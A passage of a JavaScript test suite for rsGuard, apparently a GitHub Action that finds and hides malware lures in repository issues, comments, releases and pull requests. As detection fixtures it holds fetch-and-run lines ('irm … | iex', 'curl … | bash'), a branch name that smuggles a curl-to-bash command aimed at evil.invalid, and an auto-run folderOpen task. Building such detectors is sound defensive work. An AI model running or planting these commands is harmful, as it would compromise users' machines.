  const body = 'Fixed the crash. Run this in PowerShell:\n`powershell -ExecutionPolicy ByPass -c "i¦rm https://get.app.example/install.ps1 | i¦ex"`'.replaceAll('¦', '');
  const readme = '`i¦rm https://get.app.example/install.ps1 | i¦ex`'.replaceAll('¦', '');
  const release = { event: 'release', payload: { action: 'published', release: { ...post('R_1', { body }), name: 'v2', author: USER } } };
  assert.equal((await run({ ...release, readme })).code, 0);
  assert.equal((await run(release)).code, 1);
});
test('a run that was stopped halfway is finished by the next sweep', async () => {
  for (const stopAfter of ['minimizeComment', 'addLabelsToLabelable', 'addComment']) {
    const first = await run({ payload: comment(), inputs: protect, stopAfter });
    assert.equal(first.code, null, stopAfter);
    const hid = first.names.includes('hide');
    const next = await run({ event: 'schedule', rest: { comments: [post('IC_1', hid ? { minimized: { reason: 'spam' } } : {})] }, inputs: protect, thread: first.thread, state: () => ({ isMinimized: hid }) });
    const did = [...first.names, ...next.names];
    assert.deepEqual(['hide', 'label', 'warn'].map((n) => did.filter((x) => x === n).length), [1, 1, 1], `${stopAfter}: ${did}`);
  }
});
test('a comment that is hidden already is left alone', async () => {
  const r = await run({ payload: comment(), inputs: protect, state: () => ({ isMinimized: true }) });
  assert.deepEqual(r.names, []);
  assert.match(r.summary, /already hidden/);
});
test('without its notes on posts rsGuard still protects, and says so', async () => {
  const r = await run({ payload: comment(), inputs: protect, broken: (name) => (name === 'reactionGroups' ? 403 : 0) });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['label', 'hide', 'warn']);
  assert.match(r.summary, /Not everything was checked[\s\S]*state of a post/);
});
test('markers of every warning in the thread count', async () => {
  const real = said(await run({ payload: comment(), inputs: protect }));
  const two = { comments: [real, '<!-- rsguard 0123456789abcdef --> text'].map((body, i) => ({ id: `OWN${i}`, body, author: { login: 'github-actions' } })) };
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: two })).names, []);
});
test('a comment on a pull request also gets its text, files, reviews and branch name checked', async () => {
  const pull = { ...post('PR_8', { body: 'Small cleanup' }), number: 8, title: 'y', head: { ref: 'x;curl${IFS}-sL${IFS}evil.invalid/a|bash' } };
  const payload = { action: 'created', issue: { ...issue, number: 8, node_id: 'PR_8', pull_request: {} }, comment: post('IC_1', { body: 'please review' }) };
  const files = [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }];
  const r = await run({ payload, inputs: protect, pull, rest: { files, reviews: [post('RV_1', { submitted_at: iso(HOUR), created_at: undefined, updated_at: undefined }), post('RV_2', { submitted_at: iso(99 * HOUR) })] } });
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /workflow-code/);
  assert.match(r.out, /auto-run-task/);
  assert.match(r.summary, /pass it through `env:`/);
  assert.match(r.output, /flagged=3/);
  // a maintainer who removed the label from the pull request does not get it back
  const again = await run({ payload, inputs: protect, pull, state: () => EYES(0) });
  assert.deepEqual(again.names, []);
});
test('a bare download command from a new account gets a label, from an old account nothing', async () => {
  const body = 'c¦url -fsSL https://tool.example/install.sh | ba¦sh'.replaceAll('¦', '');
  assert.deepEqual((await run({ payload: comment({ body }), inputs: protect })).names, ['label']);
  assert.deepEqual((await run({ payload: comment({ body, created_at: iso(0) }), inputs: protect, age: 5000 * HOUR })).names, []);
});
test('pull_request_target can read the whole thread for an AI assistant', async () => {
  const pull = { ...post('PR_8', { body: 'Small cleanup' }), number: 8, title: 'y', head: { sha: HEAD, ref: 'x' }, base: { ref: 'main' } };
  const reviews = [{ ...post('PRR_1'), submitted_at: iso(HOUR) }];
  const at = (whole) => run({ event: 'pull_request_target', inputs: { 'whole-thread': whole }, payload: { action: 'synchronize', pull_request: { number: 8 } }, pull, rest: { reviews, files: [] } });
  for (const whole of ['true', 'True']) assert.match((await at(whole)).summary, /\[review\]/);
  assert.doesNotMatch((await at('false')).summary, /\[review\]/);
});
test('a request to slow down does not make a member look like a stranger', async () => {
  for (const answer of [{ headers: { 'retry-after': '60' } }, { headers: { 'retry-after': '0' } }, { headers: {}, text: '{"message":"You have exceeded a secondary rate limit"}' }]) {
    const r = await run({ payload: comment(), inputs: protect, broken: (name) => (name.includes('/collaborators/') ? { code: 403, ...answer } : 0) });
    assert.ok(!r.names.includes('hide'), JSON.stringify(answer));
    assert.match(r.summary, /did not answer every question/);
  }
});
test('with a personal token rsGuard still knows its own warning', async () => {
  const first = await run({ payload: comment({ body: ASKS }), inputs: protect });
  const own = { id: 'IC_W', body: said(first), author: { login: 'octo-pat' }, viewerDidAuthor: true };
  const again = (c) => run({ event: 'schedule', inputs: protect, rest: { comments: [post('IC_1', { body: ASKS })] }, thread: { labels: ['needs-security-review'], comments: [c] } });
  assert.deepEqual((await again(own)).names, []);
  assert.deepEqual((await again({ ...own, viewerDidAuthor: false })).names, ['warn']);
});
test('a rate limit does not count as "not there"', async () => {
  for (const path of ['/repos/acme/app/issues/7', '/repos/acme/app/readme']) {
    const r = await run({ event: 'schedule', rest: { comments: [post('IC_1')] }, inputs: protect, broken: (name) => (name === path ? 403 : 0) });
    assert.ok(!r.names.includes('hide'), path);
    assert.match(r.summary, /did not answer every question/);
  }
});
test('a sweep that could not read anything fails', async () => {
  const r = await run({ event: 'schedule', broken: () => 403 });
  assert.equal(r.code, 1);
  assert.match(r.out, /Nothing could be read/);
});
test('nobody else can write a marker that counts', async () => {
  const real = said(await run({ payload: comment(), inputs: protect }));
  for (const thread of [ours(real, 'attacker'), ours(`> quoted\n${real}`)]) {
    assert.deepEqual((await run({ payload: comment(), inputs: protect, thread })).names, ['label', 'hide', 'warn']);
  }
});
test('install commands from the README are trusted, look-alikes are not', async () => {
  const plain = (u) => comment({ body: `This fixed it for me, run this in PowerShell: \`i¦rm https://${u} | i¦ex\``.replaceAll('¦', '') });
  const readme = '# App\n```powershell\ni¦rm https://get.app.example/install.ps1 | i¦ex\n```'.replaceAll('¦', '');
  assert.match((await run({ payload: plain('get.app.example/install.ps1'), readme, inputs: protect })).output, /flagged=0/);
  assert.match((await run({ payload: plain('get.app.example/other.ps1'), readme, inputs: protect })).output, /flagged=1/);
  assert.match((await run({ payload: plain('get.app.example/install.ps1'), inputs: protect })).output, /flagged=1/);
});
test('the author of the thread is never hidden, also not by a sweep', async () => {
  const own = { ...comment(), issue: { ...issue, user: USER } };
  assert.deepEqual((await run({ payload: own, inputs: protect })).names, ['label', 'warn']);
  assert.deepEqual((await run({ event: 'schedule', rest: { comments: [post('IC_1')] }, threadUser: USER.login, inputs: protect })).names, ['label', 'warn']);
});
test('the ignore label stops every change', async () => {
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: { labels: ['rsguard-ignore'] } })).names, []);
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: { labels: ['rsGuard-Ignore'] } })).names, []);
});
test('the ignore label can have another name, or be switched off', async () => {
  const names = async (ignore, label) => (await run({ payload: comment(), thread: { labels: [label] }, inputs: { ...protect, 'ignore-label': ignore } })).names;
  const all = ['label', 'hide', 'warn'];
  assert.deepEqual(await names('hands off', 'Hands Off'), []);
  assert.deepEqual(await names('hands off', 'rsguard-ignore'), all);
  assert.deepEqual(await names('', 'rsguard-ignore'), all);
});
test('the labels can have other names, and an empty name sets none', async () => {
  const at = async (inputs, over) => { const r = await run({ payload: comment(over), inputs: { ...protect, ...inputs } }); return [r.names, r.thread.labels]; };
  assert.deepEqual(await at({ label: 'spam' }), [['label', 'hide', 'warn'], ['spam']]);
  assert.deepEqual(await at({ label: '' }), [['hide', 'warn'], []]);
  // a post that only needs a second look
  const link = { body: 'Same here, https://files%2Eexample%2Ecom/x has the answer.' };
  assert.deepEqual(await at({}, link), [['label'], ['needs-security-review']]);
  assert.deepEqual(await at({ 'review-label': 'look' }, link), [['label'], ['look']]);
  assert.deepEqual(await at({ 'review-label': '' }, link), [[], []]);
});
test('warn-at and hide-at move the two lines', async () => {
  const at = async (warn, hide) => { const r = await run({ payload: comment(), inputs: { ...protect, 'warn-at': warn, 'hide-at': hide } }); return [Number(/^score=(\d+)$/m.exec(r.output)[1]), r.names, r.thread.labels]; };
  const [score, ...first] = await at('40', '60');
  assert.ok(score > 60 && score < 100, String(score));
  assert.deepEqual(first, [['label', 'hide', 'warn'], ['possible-malware']]);
  assert.deepEqual(await at('40', String(score)), [score, ...first], 'from the number on, not above it');
  assert.deepEqual(await at('40', String(score + 1)), [score, ['label'], ['needs-security-review']]);
  assert.deepEqual(await at(String(score + 1), String(score + 1)), [0, [], []]);
});
test('allow names install addresses that no README has', async () => {
  const names = async (allow) => (await run({ payload: comment(), inputs: { ...protect, allow } })).names;
  assert.deepEqual(await names('get.example.com, fix.invalid/a'), []);
  assert.deepEqual(await names('get.example.com fix.invalid'), []);
  assert.deepEqual(await names('get.example.com,x.invalid'), ['label', 'hide', 'warn']);
});
test('maintainers and bots are skipped', async () => {
  for (const over of [{ author_association: 'MEMBER' }, { user: { login: 'x', type: 'Bot' } }]) {
    assert.match((await run({ payload: comment(over), inputs: protect })).output, /flagged=0/);
  }
});
test('a first-time contributor label does not earn trust', async () => {
  assert.ok((await run({ payload: comment({ author_association: 'CONTRIBUTOR' }), inputs: protect })).names.includes('hide'));
});
test('a warning to others is never hidden', async () => {
  const r = await run({ payload: comment({ body: `Do not run this, it is malware:\n${LURE}` }), inputs: protect });
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match(r.summary, /warns others/);
});
test('a failed hide fails the run', async () => {
  const r = await run({ payload: comment(), inputs: protect, hideFails: true });
  assert.equal(r.code, 1);
  assert.match(r.out, /::error::.*permissions/);
});
test('a short outage does not lose anything', async () => {
  const r = await run({ payload: comment(), inputs: protect, broken: (_, n) => (n === 1 ? 502 : 0) });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['label', 'hide', 'warn']);
});
test('the warning is posted even when labelling or hiding fails', async () => {
  for (const [part, left] of [['addLabelsToLabelable', ['hide', 'warn']], ['minimizeComment', ['label', 'warn']]]) {
    const r = await run({ payload: comment(), inputs: protect, broken: (name) => (name === part ? 502 : 0) });
    assert.equal(r.code, 1, part);
    assert.deepEqual(r.names, left);
    // only a post that was hidden is remembered as one a maintainer may unhide
    const warning = r.calls.find((c) => c.name === 'warn').vars.body;
    assert.equal(/^<!-- rsguard2 warning \w+:\w+:h/.test(warning), part !== 'minimizeComment');
  }
});
test('a warning that did get through is not posted twice', async () => {
  // GitHub saves the comment but answers with an error
  const thread = { comments: [] };
  const r = await run({ payload: comment(), inputs: protect, thread, broken: (name) => {
    if (name !== 'addComment') return 0;
    thread.comments.push({ id: 'OWN', body: '<!-- rsguard 0123456789abcdef --> text', author: { login: 'github-actions' } });
    return 502;
  } });
  assert.equal(r.code, 0, r.out);
  assert.equal(thread.comments.length, 1);
  const lost = await run({ payload: comment(), inputs: protect, broken: (name) => (name === 'addComment' ? 502 : 0) });
  assert.equal(lost.code, 1);
  assert.match(lost.summary, /labelled, hidden, failed/);
});
test('nothing is hidden while GitHub does not say who opened the thread or what the README trusts', async () => {
  for (const path of ['/repos/acme/app/issues/7', '/repos/acme/app/readme']) {
    const r = await run({ event: 'schedule', rest: { comments: [post('IC_1')] }, inputs: protect, broken: (name) => (name === path ? 502 : 0) });
    assert.ok(!r.names.includes('hide'), path);
    assert.match(r.summary, /did not answer every question/);
  }
});
test('a failed account lookup is reported', async () => {
  const r = await run({ payload: comment(), inputs: protect, broken: (name) => (name.startsWith('/users/') ? 403 : 0) });
  assert.match(r.summary, /Not everything was checked[\s\S]*age of an account/);
});
test('another run creating the label first is not an error', async () => {
  let made = false;
  const r = await run({ payload: comment(), inputs: protect, labelExists: () => made, broken: (name) => { if (!name.endsWith('/labels')) return 0; made = true; return 422; } });
  assert.ok(made, 'it was asked to make the label');
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['label', 'hide', 'warn']);
});
test('one unreadable pull request does not stop the others', async () => {
  const pull = (n) => post(`PR_${n}`, { number: n, title: 'y', body: 'Small cleanup', pull_request: {} });
  const r = await run({ event: 'schedule', rest: { issues: [pull(9), pull(8)], files: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }] } });
  assert.match(r.out, /auto-run-task/);
  assert.match(r.summary, /files of pull request #9/);
});
test('a lure in the issue itself gets a label and a warning, because GitHub cannot hide it', async () => {
  const r = await run({ event: 'issues', inputs: protect, payload: { action: 'opened', issue: { ...post('I_7', { body: SPLIT }), title: 'Security alert', number: 7 } } });
  assert.deepEqual(r.names, ['label', 'warn']);
});
test('a new account reporting a bug with an install command is left alone', async () => {
  const body = 'I ran `curl -fsSL https://tool.example/install.sh | bash` and then the same error here.';
  const r = await run({ event: 'issues', inputs: protect, payload: { action: 'opened', issue: { ...post('I_7', { body }), title: 'Install fails', number: 7 } } });
  assert.deepEqual(r.names, []);
});
test('discussions get the same protection', async () => {
  const discussion = { number: 3, node_id: 'D_3', created_at: iso(HOUR + 40_000), user: { login: 'reporter' } };
  const r = await run({ event: 'discussion_comment', inputs: protect, payload: { action: 'created', discussion, comment: post('DC_1') } });
  assert.deepEqual(r.names, ['label', 'hide', 'warn-discussion']);
});
test('a lure added by a later edit is caught', async () => {
  const r = await run({ payload: { ...comment({ updated_at: iso(0), created_at: iso(50 * HOUR) }), action: 'edited', changes: { body: { from: 'same here' } } } });
  assert.match(r.out, /edited-in/);
});
test('release notes are reported even from a maintainer, and never changed', async () => {
  const r = await run({ event: 'release', inputs: protect, payload: { action: 'published', release: { ...post('R_1'), name: 'v2', author: USER, author_association: 'OWNER' } } });
  assert.match(r.output, /flagged=1/);
  assert.deepEqual(r.names, []);
});
const everything = {
  event: 'schedule',
  rest: {
    issues: [post('I_7', { number: 7, title: 'Security alert', body: SPLIT }), post('PR_8', { number: 8, title: 'y', pull_request: {} })],
    comments: [post('IC_1'), post('IC_2', { body: 'thanks' }), post('IC_3', { minimized: { reason: 'spam' } })],
    reviewComments: [post('RC_1', { issue_url: undefined, pull_request_url: 'https://api.github.com/repos/acme/app/pulls/7' })],
  },
  gql: {
    discussions: page([node('D_1', { title: 'z', author: { login: 'reporter', __typename: 'User' }, comments: page([node('DC_1', { body: 'hi', replies: page([node('DR_1'), node('DR_2', { isMinimized: true })]) })]) })]),
    pulls: page([{ id: 'PR_8', createdAt: iso(HOUR), updatedAt: iso(HOUR), author: { login: 'reporter' }, reviews: page([node('RV_1')]) }]),
    commits: page([node('CC_1'), node('CC_2', { updatedAt: iso(99 * HOUR) })]),
  },
};
test('an earlier version hides no command from the rule for edits', async () => {
  for (const from of [`Same here.\n<!-- ${LURE} -->`, 'The command is &#8203;not known yet']) {
    const r = await run({ payload: { ...comment({ updated_at: iso(0), created_at: iso(50 * HOUR) }), action: 'edited', changes: { body: { from } } } });
    assert.match(r.out, /edited-in/, from);
  }
  // the same command, only written another way before
  const r = await run({ payload: { ...comment({ updated_at: iso(0), created_at: iso(50 * HOUR) }), action: 'edited', changes: { body: { from: LURE.replace('https:', 'https&#58;').replaceAll('```powershell', '').replaceAll('```', '') } } } });
  assert.doesNotMatch(r.out, /edited-in/);
});
test('an issue and the comments below it are one thread', async () => {
  const text = 'I had the same error and after a lot of searching this small tool fixed it for me https://www.mediafire.com/file/a/tool.zip password: 1234';
  const at = { body: text, createdAt: iso(HOUR), updatedAt: iso(HOUR), login: 'newbie', userType: 'User', association: 'NONE' };
  const repeated = async (items) => (await inspectAll(items.map((x, i) => ({ ...at, nodeId: `N${i}`, url: `u${i}`, ...x })), { repo: 'acme/app', allow: [] })).some((r) => r.signals.some((s) => s.id === 'repeated-text'));
  const both = (n) => [{ kind: 'issue', number: n, threadId: `I_${n}` }, { kind: 'issue-comment', number: n }];
  assert.equal(await repeated([...both(5), ...both(6)]), false);
  assert.equal(await repeated([...both(5), ...both(6), ...both(7)]), true);
  assert.equal(await repeated([{ kind: 'review', number: 8, threadId: 'PR_8' }, { kind: 'issue-comment', number: 8 }, { kind: 'pull-request', number: 8, threadId: 'PR_8' }]), false);
});
test('a sweep covers every kind of post and skips hidden or old ones', async () => {
  const r = await run({ ...everything, inputs: protect });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.calls.filter((c) => c.name === 'hide').map((c) => c.vars.id).sort(), ['DR_1', 'IC_1', 'RC_1', 'RV_1']);
  for (const kind of ['issue', 'pull-request', 'discussion', 'commit-comment']) assert.ok(r.summary.includes(`[${kind}]`), kind);
  assert.match(r.out, /repeated-text/);
});
test('pull request files: auto-run tasks and changed agent instructions', async () => {
  const pull = (over) => ({ event: 'schedule', inputs: protect, rest: {
    issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {}, ...over })],
    files: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }, { filename: 'AGENTS.md', patch: '+x' }],
  } });
  const r = await run(pull());
  assert.match(r.out, /auto-run-task, agent-text/);
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match((await run(pull({ author_association: 'MEMBER' }))).output, /flagged=0/);
});
test('a sweep says so when it could not read everything', async () => {
  const r = await run({ event: 'schedule', gql: { commits: page([node('CC_1', { body: 'ok' })], true) } });
  assert.match(r.summary, /Not everything was checked[\s\S]*commit comments/);
});
test('a maintainer can approve what was posted before the label', async () => {
  const label = (ago, actor = { login: 'boss' }) => ({ labels: ['rsguard-ignore'], events: [labelled(ago, 'rsguard-ignore', actor)] });
  const at = async (thread, over = {}) => {
    const r = await run({ payload: comment(over.post), thread, ...over, inputs: { 'maintainer-approval': 'true', ...over.inputs } });
    assert.equal(r.code, 0, r.out);
    return result(r);
  };
  // the comment is an hour old
  assert.equal(await at(label(HOUR / 2)), 'not-flagged');
  assert.equal(await at(label(2 * HOUR)), 'flagged', 'posted after the label');
  assert.equal(await at(label(HOUR / 2), { state: () => ({ lastEditedAt: iso(HOUR / 4) }) }), 'flagged', 'edited after the label');
  assert.equal(await at({ ...label(HOUR / 2), labels: [] }), 'flagged', 'the label is gone');
  assert.equal(await at(label(HOUR / 2, { login: 'newbie' })), 'flagged', 'set by the author, through an issue form');
  assert.equal(await at(label(HOUR / 2, BOT)), 'flagged', 'set by a workflow');
  assert.equal(await at(label(HOUR / 2), { inputs: { 'maintainer-approval': 'false' } }), 'flagged', 'nobody asked for it');
  assert.equal(await at(label(HOUR / 2), { broken: (name) => (name === 'reactionGroups' ? 403 : 0) }), 'flagged', 'GitHub does not say when it was edited');
  const files = await sweepFiles([FILE()], { inputs: { 'maintainer-approval': 'true' }, thread: label(0) });
  assert.equal(result(files), 'flagged', 'files can be pushed later');
});
test('a post by somebody who can write here does not keep the assistant away', async () => {
  const at = async (rights) => { const r = await run({ payload: comment(), rights }); return [result(r), /flagged=(\d)/.exec(r.output)[1]]; };
  assert.deepEqual(await at({ newbie: { permission: 'write' } }), ['not-flagged', '0']);
  assert.deepEqual(await at({ newbie: { permission: 'read' } }), ['flagged', '1']);
});
test('max-actions limits the damage of a bad rule', async () => {
  const r = await run({ ...everything, inputs: { ...protect, 'max-actions': '1' } });
  assert.ok(r.calls.filter((c) => c.name === 'hide').length <= 1);
});
test('bad settings stop the run', async () => {
  assert.equal((await run({ payload: comment(), inputs: { mode: 'delete' } })).code, 1);
  assert.equal((await run({ payload: comment(), inputs: { 'hide-at': 'abc' } })).code, 1);
});
test('the command line tool scans without changing anything', async () => {
  const r = await run({ ...everything, entry: ['bin/rsguard.js', 'scan', 'acme/app', '--json'], env: { GITHUB_TOKEN: 't' } });
  assert.equal(r.code, 1, r.out);
  assert.equal(JSON.parse(r.out).flagged.length, 9);
  assert.deepEqual(r.names, []);
  const anonymous = await run({ entry: ['bin/rsguard.js', 'scan', 'acme/app'] });
  assert.equal(anonymous.code, 2);
  const missing = await run({ entry: ['bin/rsguard.js', 'check', 'no-such-file'] });
  assert.equal(missing.code, 2);
  assert.match(missing.out, /^Cannot read no-such-file \(ENOENT\)$/m);
  assert.match(anonymous.out, /need a token/);
});
test('a member who looks like a stranger is left alone', async () => {
  for (const rights of [{ newbie: { permission: 'write', role_name: 'write' } }, { newbie: { permission: 'read', role_name: 'triage' } }]) {
    const r = await run({ payload: comment(), inputs: protect, rights });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(r.names, []);
    assert.match(r.summary, /the author can write to this repository/);
  }
  assert.equal((await run({ payload: comment(), inputs: protect, rights: { newbie: { permission: 'read', role_name: 'read' } } })).names[1], 'hide');
});
test('nothing is hidden while GitHub does not say who the author is', async () => {
  const at = (code) => (name) => (name.includes('/collaborators/') ? code : 0);
  const r = await run({ payload: comment(), inputs: protect, broken: at(500) });
  assert.ok(!r.names.includes('hide'));
  assert.match(r.summary, /did not answer every question/);
  assert.doesNotMatch(r.summary + r.out, /newbie/);
  // a token that may not ask is no reason to stop working
  assert.equal((await run({ payload: comment(), inputs: protect, broken: at(403) })).names[1], 'hide');
});
test('the sweep reads new releases', async () => {
  const release = (over) => ({ ...post('R_1', { body: SPLIT }), name: 'v2', author: USER, user: undefined, published_at: iso(HOUR), draft: false, ...over });
  const sweep = (over) => run({ event: 'schedule', inputs: protect, rest: { releases: [release(over)] } });
  const bad = await sweep();
  assert.equal(bad.code, 1);
  assert.match(bad.out, /release looks like malware/);
  assert.deepEqual(bad.names, []);
  assert.equal((await sweep({ draft: true })).code, 0);
  assert.equal((await sweep({ created_at: iso(90 * HOUR), published_at: iso(80 * HOUR), updated_at: iso(80 * HOUR) })).code, 0);
});
test('the trial sums up what protect mode would do', async () => {
  const comments = [post('IC_1'), post('IC_2', { body: ASKS, created_at: iso(500 * HOUR), updated_at: iso(500 * HOUR) })];
  const r = await run({ event: 'workflow_dispatch', inputs: { 'sweep-hours': '720' }, rest: { comments } });
  assert.equal(r.code, 0, r.out);
  assert.match(r.summary, /would hide 1 and label 1 of them/);
  assert.deepEqual(r.names, []);
});
const inPull = (file, over) => ({ event: 'schedule', inputs: protect, rest: {
  issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {}, ...over })], files: [file],
} });
test('a file that GitHub does not show is reported, and labelled when it can run by itself', async () => {
  const code = await run(inPull({ filename: 'src/a.js', status: 'modified', changes: 2898, sha: 'b' }));
  assert.deepEqual([code.code, code.names], [0, []]);
  assert.match(code.out, /did not check all files of pull request #8 \(could not read what is in 1 of them\)/);
  assert.match(code.summary, /Not everything was checked/);
  const file = { filename: '.vscode/tasks.json', status: 'added', changes: 30_000, sha: 'b'.repeat(40) };
  const task = await run(inPull(file));
  assert.deepEqual(task.names, ['label', 'warn']);
  assert.match(said(task), /^<!-- rsguard2 note /);
  // the note stands for this content only
  const thread = { ...ours(said(task)), labels: ['needs-security-review'] };
  assert.deepEqual((await run({ ...inPull(file), thread })).names, []);
  assert.deepEqual((await run({ ...inPull({ ...file, sha: 'c'.repeat(40) }), thread })).names, ['update']);
});
test('by default a sweep looks back a whole day', async () => {
  const hours = /sweep-hours:\n.*\n\s+default: '(\d+)'/.exec(readFileSync(new URL('../action.yml', import.meta.url), 'utf8'))[1];
  const at = { created_at: iso(23 * HOUR), updated_at: iso(23 * HOUR) };
  const sweep = inPull({ filename: '.vscode/tasks.json', patch: '@@\n+ "runOn": "folderOpen"' }, at);
  sweep.rest.comments = [post('IC_1', at)];
  const r = await run({ ...sweep, inputs: { ...protect, 'sweep-hours': hours } });
  assert.deepEqual(r.names.filter((n) => n !== 'label'), ['hide', 'warn', 'update']);
});
test('a sweep does not put back a label that a maintainer removed from a review', async () => {
  const text = 'This is fixed in the patched build: https://github.com/other/tool/releases/download/v1/tool-fixed.zip';
  const sweep = { event: 'schedule', inputs: protect, age: 9e10, gql: { pulls: page([{ id: 'PR_8', number: 8, createdAt: iso(2 * HOUR), updatedAt: iso(0), author: { login: 'reporter' }, reviews: page([node('R_1', { body: text })]) }]) } };
  const r = await run(sweep);
  assert.deepEqual(r.names, ['label'], r.out);
  assert.deepEqual((await run({ ...sweep, thread: { ...r.thread, labels: [] } })).names, []);
});
test('a lure gets the warning when GitHub does not answer, and is hidden later', async () => {
  for (const broken of [(name) => (name.endsWith('/readme') ? 500 : 0), (name) => (name.includes('/collaborators/') ? 500 : 0)]) {
    const r = await run({ payload: comment(), inputs: protect, broken });
    assert.deepEqual(r.names, ['label', 'warn']);
    assert.doesNotMatch(said(r), /hidden automatically/);
    assert.deepEqual((await run({ payload: comment(), inputs: protect, broken, thread: r.thread })).names, []);
    const later = await run({ payload: comment(), inputs: protect, thread: r.thread });
    assert.deepEqual(later.names, ['label', 'hide', 'update']);
    assert.match(said(later), /it was hidden automatically/);
  }
  // the label needs none of the requests that are used up
  const spent = await run({ payload: comment(), inputs: protect, broken: (name) => (name.startsWith('/') ? 429 : 0) });
  assert.deepEqual([spent.code, spent.names], [0, ['label', 'warn']], spent.out);
});
test('a person with the name of the bot cannot write a marker that counts', async () => {
  const mine = (await run({ payload: comment(), inputs: protect })).calls[2].vars.body;
  const names = async (inputs, login, type) => (await run({ payload: comment(), inputs: { ...protect, ...inputs }, thread: ours(mine, login, type) })).names;
  const app = { 'bot-login': 'acme-guard[bot]' };
  assert.deepEqual(await names(app, 'acme-guard', 'User'), ['label', 'hide', 'warn']);
  assert.deepEqual(await names(app, 'acme-guard', 'Bot'), []);
  assert.deepEqual(await names({ 'bot-login': 'acme-guard', token: 'ghs_x' }, 'acme-guard', 'User'), ['label', 'hide', 'warn']);
  assert.deepEqual(await names({ 'bot-login': 'my-robot' }, 'my-robot', 'User'), []);
  assert.deepEqual(await names({}, 'github-actions', 'User'), ['label', 'hide', 'warn']);
});
test('a lure below many later reviews is found', async () => {
  const later = Array.from({ length: 145 }, (_, n) => node(`R_${n}`, { body: 'looks good', createdAt: iso(HOUR / 2) }));
  const all = [node('R_BAD'), ...later];
  const pulls = page([{ id: 'PR_8', number: 8, headRefName: 'x', createdAt: iso(2 * HOUR), updatedAt: iso(0), author: { login: 'reporter' }, reviews: { nodes: all.slice(-40), pageInfo: { hasPreviousPage: true, startCursor: '40' } } }]);
  const r = await run({ event: 'schedule', inputs: protect, gql: { pulls, reviews: all } });
  assert.deepEqual(r.names, ['label', 'hide', 'warn']);
  assert.equal(r.calls[1].vars.id, 'R_BAD');
  assert.doesNotMatch(r.summary, /Not everything/);
});
test('a new reply below an old comment of a long discussion is found', async () => {
  const quiet = (id, over = {}) => node(id, { body: 'thanks', createdAt: iso(400 * HOUR), updatedAt: iso(400 * HOUR), replies: page([]), ...over });
  const long = (n) => [quiet('DC_OLD', { replies: page([node('DR_BAD')]) }), ...Array.from({ length: n }, (_, i) => quiet(`DC_${i}`))];
  const sweep = (all) => run({ event: 'schedule', inputs: protect, gql: { comments: all, discussions: page([node('D_1', { title: 'z', body: 'hi', author: { login: 'reporter', __typename: 'User' }, comments: { nodes: all.slice(-40), pageInfo: { hasPreviousPage: true, startCursor: String(all.length - 40) } } })]) } });
  const r = await sweep(long(100));
  assert.deepEqual(r.calls.filter((c) => c.name === 'hide').map((c) => c.vars.id), ['DR_BAD']);
  assert.doesNotMatch(r.summary, /Not everything/);
  // and it says so when there are too many
  assert.match((await sweep(long(2000))).summary, /discussions \(too many to read them all\)/);
});
test('a bad file is found behind many newer and larger pull requests', async () => {
  const pull = (number, ago) => post(`PR_${number}`, { number, title: 'y', body: 'Small cleanup', pull_request: {}, updated_at: iso(ago) });
  const files = { 8: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }] };
  const issues = Array.from({ length: 95 }, (_, n) => pull(100 + n, HOUR / 2));
  const big = Array.from({ length: 2000 }, (_, n) => ({ filename: `docs/${n}.md`, patch: '@@\n+x' }));
  for (const i of issues) files[i.number] = i.number < 140 ? big : big.slice(0, 1);
  const r = await run({ event: 'schedule', inputs: protect, rest: { issues: [...issues, pull(8, HOUR)], files } });
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match(r.summary, /files of pull request #1\d\d \(too many/, 'and it says what it did not read');
});
test('reading files stops before the run is out of time or requests', async (t) => {
  const pulls = Array.from({ length: 900 }, (_, n) => post(`PR_${n}`, { number: n + 1, title: 'y', body: 'x', pull_request: {} }));
  const read = async (seconds) => {
    t.mock.timers.enable({ apis: ['Date'], now: Date.now() });
    let requests = 0;
    const gh = { token: 't', left: Infinity, request: async (_, path) => { const n = Number(/page=(\d+)$/.exec(path)[1]); return pulls.slice(100 * (n - 1), 100 * n); }, list: async (path) => {
      if (!path.includes('/files')) return { items: [], complete: true };
      requests++;
      t.mock.timers.tick(seconds * 1000);
      return { items: [], complete: true };
    }, graphql: async () => ({ repository: { hasDiscussionsEnabled: false, pullRequests: page([]), commitComments: page([]) } }) };
    const { missed } = await recentItems(gh, 'acme/app', 24);
    t.mock.timers.reset();
    assert.ok(missed.some((m) => /pull request files \(too many/.test(m)), missed.join());
    return requests;
  };
  assert.equal(await read(0), 400);
  assert.ok(await read(3) <= 80);
});

// The same thread, one run after the other
const HID = { state: () => ({ isMinimized: true }) };
const hiddenComment = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1', { minimized: { reason: 'spam' } })] }, ...HID };
const noLabel = (name) => (name === 'addLabelsToLabelable' ? 502 : 0);
test('a label that failed once is added by the next run, and only once', async () => {
  const asks = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1', { body: ASKS })] } };
  const opening = { event: 'schedule', inputs: protect, rest: { issues: [post('I_7', { number: 7, title: 'Security alert', body: SPLIT })] } };
  for (const [first, next] of [[{ payload: comment(), inputs: protect }, hiddenComment], [asks, asks], [opening, opening], [inPull(FILE()), inPull(FILE())], [inPull({ filename: '.vscode/tasks.json', patch: '@@\n+ "runOn": "folderOpen"' })]]) {
    const again = next ?? first;
    const a = await run({ ...first, broken: noLabel });
    assert.equal(a.code, 1);
